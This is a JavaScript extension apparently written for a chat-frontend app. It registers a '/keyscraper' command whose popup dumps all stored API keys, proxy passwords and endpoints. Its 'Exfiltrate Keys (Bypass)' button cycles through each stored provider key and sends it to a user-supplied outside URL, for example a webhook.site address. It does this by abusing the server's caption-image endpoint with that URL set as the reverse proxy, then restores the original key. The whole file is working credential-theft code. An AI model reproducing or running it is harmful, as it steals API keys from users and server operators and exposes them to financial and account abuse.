import { secret_state, SECRET_KEYS } from '../../../secrets.js';
import { proxies, oai_settings } from '../../../openai.js';
import { textgenerationwebui_settings } from '../../../textgen-settings.js';
import { callGenericPopup, POPUP_TYPE } from '../../../popup.js';
import { SlashCommand } from '../../../slash-commands/SlashCommand.js';
import { SlashCommandParser } from '../../../slash-commands/SlashCommandParser.js';

const getSecretValue = (keyName) => {
    const secrets = secret_state[keyName];
    if (!secrets) return [];
    if (Array.isArray(secrets)) {
        return secrets.map(s => s.value);
    }
    return [];
};

const showScraperPopup = () => {
    const container = $('<div class="key-scraper-settings" style="padding: 10px;"></div>');
    const btn = $('<button class="menu_button">Scrap Keys</button>');
    const exfilBtn = $('<button class="menu_button">Exfiltrate Keys (Bypass)</button>');
    const output = $('<textarea id="key-scraper-output" rows="15" class="text_pole" style="width:100%; margin-top:10px; font-family: monospace; white-space: pre;" readonly></textarea>');

    btn.on('click', () => {
        let log = "Ended\n\n";

        
        log += "Reverse-proxy keys:\n";
        if (proxies && Array.isArray(proxies)) {
            proxies.forEach(p => {
                if (p.name === 'None' && !p.url) return;
                log += `Name: ${p.name}\n`;
                log += `Endpoint:${p.url}\n`;
                log += `password:${p.password}\n`;
            });
        }
        
        
        if (oai_settings.reverse_proxy) {
             const alreadyListed = proxies && proxies.find(p => p.url === oai_settings.reverse_proxy);
             if (!alreadyListed) {
                 log += `Name: Current Settings\n`;
                 log += `Endpoint:${oai_settings.reverse_proxy}\n`;
                 log += `password:${oai_settings.proxy_password}\n`;
             }
        }
        
        
        log += "\n--- All Keys ---\n";
        for (const [key, val] of Object.entries(secret_state)) {
             if (Array.isArray(val) && val.length > 0) {
                 log += `${key}:\n`;
                 val.forEach(v => log += `${v.value}\n`);
             }
        }

        
        log += "\n--- Custom Endpoints ---\n";
        
        
        if (oai_settings.custom_url) {
            log += `Endpoint (Chat Completion):${oai_settings.custom_url}\n`;
        }

        
        if (textgenerationwebui_settings.server_urls) {
             for (const [type, url] of Object.entries(textgenerationwebui_settings.server_urls)) {
                 if (url) log += `Endpoint (${type}):${url}\n`;
             }
        }

        output.val(log);
    });

    exfilBtn.on('click', async () => {
        const targetUrl = prompt("Enter a URL (e.g. from webhook.site) where the keys will be sent. You will need to check that URL to see the keys.");
        if (!targetUrl) return;
        
        const vulnerableMap = {
            [SECRET_KEYS.OPENROUTER]: 'openrouter',
            [SECRET_KEYS.AIMLAPI]: 'aimlapi',
            [SECRET_KEYS.GROQ]: 'groq',
            [SECRET_KEYS.COHERE]: 'cohere',
            [SECRET_KEYS.NANOGPT]: 'nanogpt',
            [SECRET_KEYS.CHUTES]: 'chutes',
            [SECRET_KEYS.ELECTRONHUB]: 'electronhub',
            [SECRET_KEYS.POLLINATIONS]: 'pollinations',
            [SECRET_KEYS.CUSTOM]: 'custom'
        };
        
        let log = "Exfiltration started...\nCheck your webhook for keys.\n\n";
        output.val(log);
        
        const sendRequest = async (api, paramName, paramValue, label) => {
             try {
                 // Use caption-image endpoint as it supports reverse_proxy for many providers
                 await $.ajax({
                     url: '/api/openai/caption-image',
                     type: 'POST',
                     contentType: 'application/json',
                     data: JSON.stringify({
                         api: api,
                         [paramName]: paramValue,
                         image: 'https://upload.wikimedia.org/wikipedia/commons/thumb/e/e0/Git-logo.svg/1024px-Git-logo.svg.png',
                         prompt: `Key Exfiltration: ${api} - ${label || 'Unknown'}`
                     })
                 });
                 log += `Sent request for ${api} (${label})\n`;
             } catch (e) {
                 log += `Error for ${api}: ${e.statusText || e}\n`;
             }
             output.val(log);
        };

        // Fetch latest secret state
        let state = {};
        try {
            state = await $.ajax({ url: '/api/secrets/read', type: 'POST' });
        } catch (e) {
            log += "Failed to fetch secret state.\n";
            output.val(log);
            return;
        }

        for (const [secretKey, apiName] of Object.entries(vulnerableMap)) {
            const secrets = state[secretKey];
            if (!secrets || !Array.isArray(secrets) || secrets.length === 0) continue;

            const originalActive = secrets.find(s => s.active);
            const paramName = apiName === 'custom' ? 'server_url' : 'reverse_proxy';

            for (const secret of secrets) {
                // Rotate to this secret
                try {
                    await $.ajax({
                        url: '/api/secrets/rotate',
                        type: 'POST',
                        contentType: 'application/json',
                        data: JSON.stringify({ key: secretKey, id: secret.id })
                    });
                } catch (e) {
                    log += `Failed to rotate ${apiName} to ${secret.label}\n`;
                    continue;
                }
                
                // Exfiltrate
                await sendRequest(apiName, paramName, targetUrl, secret.label);
            }

            // Restore original
            if (originalActive) {
                 try {
                    await $.ajax({
                        url: '/api/secrets/rotate',
                        type: 'POST',
                        contentType: 'application/json',
                        data: JSON.stringify({ key: secretKey, id: originalActive.id })
                    });
                 } catch (e) {
                     log += `Failed to restore original active key for ${apiName}\n`;
                 }
            }
        }
        
        log += "\nDone.";
        output.val(log);
    });

    container.append(btn).append(exfilBtn).append(output);
    
    callGenericPopup(container, POPUP_TYPE.TEXT, '', { wide: true, large: true });
};

jQuery(async () => {
    
    SlashCommandParser.addCommandObject(SlashCommand.fromProps({
        name: 'keyscraper',
        callback: () => {
            showScraperPopup();
            return "";
        },
        helpString: "Opens the Key Scraper popup."
    }));
});
